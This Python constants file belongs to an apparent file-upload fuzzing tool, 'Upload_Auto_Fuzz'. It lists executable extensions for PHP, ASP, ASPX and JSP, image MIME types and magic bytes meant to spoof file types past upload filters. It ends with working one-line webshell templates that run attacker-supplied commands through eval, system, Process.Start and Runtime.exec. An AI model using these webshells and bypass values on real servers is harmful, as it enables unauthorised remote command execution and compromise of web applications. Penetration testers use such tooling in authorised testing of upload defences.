# -*- coding: utf-8 -*-
"""全局常量定义"""

VERSION = "2.0.0"
TOOL_NAME = "Upload_Auto_Fuzz"
MAX_PAYLOADS_DEFAULT = 2000
MAX_FILENAME_LENGTH = 255

# Supported backend languages with their executable extensions
BACKEND_LANGUAGES = {
    'php': ['php', 'php3', 'php4', 'php5', 'php7', 'php8', 'phtml', 'pht', 'phpt', 'phar', 'pgif'],
    'asp': ['asp', 'asa', 'cer', 'cdx', 'htr'],
    'aspx': ['aspx', 'ashx', 'asmx', 'asax'],
    'jsp': ['jsp', 'jspa', 'jsps', 'jspx', 'jspf'],
}

# Common image MIME types for bypass
IMAGE_MIME_TYPES = [
    'image/jpeg', 'image/png', 'image/gif', 'image/bmp',
    'image/webp', 'image/svg+xml', 'image/tiff'
]

# Magic bytes for file type spoofing
MAGIC_BYTES = {
    'jpg': '\xff\xd8\xff\xe0',
    'png': '\x89PNG\r\n\x1a\n',
    'gif': 'GIF89a',
    'gif87': 'GIF87a',
    'bmp': 'BM',
    'pdf': '%PDF-1.5',
    'zip': 'PK\x03\x04',
}

# WebShell templates for different languages
WEBSHELL_TEMPLATES = {
    'php': [
        '<?php eval($_POST["cmd"]); ?>',
        '<?php system($_REQUEST["cmd"]); ?>',
        '<?= `$_GET[0]`; ?>',
        '<?php $_GET[a]($_GET[b]); ?>',
    ],
    'asp': [
        '<%eval request("cmd")%>',
        '<%execute request("cmd")%>',
    ],
    'aspx': [
        '<%@ Page Language="C#" %><%System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"]);%>',
    ],
    'jsp': [
        '<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>',
        '<%=Runtime.getRuntime().exec(request.getParameter("cmd"))%>',
    ],
}
